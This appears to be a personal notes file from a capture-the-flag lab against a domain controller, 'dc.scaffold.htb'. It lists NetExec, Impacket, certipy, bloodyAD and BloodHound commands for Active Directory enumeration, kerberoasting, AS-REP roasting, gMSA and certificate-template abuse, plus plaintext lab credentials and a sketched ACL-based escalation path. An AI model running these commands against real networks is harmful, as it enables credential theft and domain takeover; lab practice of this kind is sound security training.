nxc smb dc.scaffold.htb --generate-hosts-file hosts

nxc smb dc.scaffold.htb --generate-krb5-file krb5.conf

ntpdate dc.scaffold.htb

nxc smb dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach'

nxc smb dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k

getTGT.py 'scaffold.htb/j.harris:Harr1sHelpdesk2026!Breach'

KRB5CCNAME=j.harris.ccache evil-winrm-py -i dc.scaffold.htb -k

// account disabled
nxc smb dc.scaffold.htb -u m.carter -p 'BlueSkyTempReset2026!'

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k --kerberoast kerberoastLDAP

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k --asreproast asreproastLDAP

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k --gmsa

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k -M adcs

KRB5CCNAME=j.harris.ccache certipy find -vulnerable -stdout -k -target dc.scaffold.htb -dc-host dc.scaffold.htb -ns 10.129.246.248

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' --dc-list

nxc ldap dc.scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -k -M groupmembership -o USER=j.harris

KRB5CCNAME=j.harris.ccache bloodyAD --host dc.scaffold.htb -d scaffold.htb -k get writable


KRB5CCNAME=j.harris.ccache bloodhound-ce-python -d scaffold.htb -u j.harris -p 'Harr1sHelpdesk2026!Breach' -ns 10.129.246.248 --zip -c ALl

# nxc ... -M get-desc-users
# just seems like nxc --users
# lookupsid.py j.harris@dc.scaffold.htb

# MDT exploit 
https://github.com/garrettfoster13/wtftp
https://github.com/manbahadurthapa1248/MDT-XXE-exploit

# Bloodhoud path 
# Package_Developers -> Deploy_Operators -> Endpoint Remote Management -> Helpdesk 
# -> Quarantined_Accounts -> Identity_Operations.

# .wilson -> AddSelf on Helpdesk operator -> GenericWrite on m.carter -> flip userAccountControl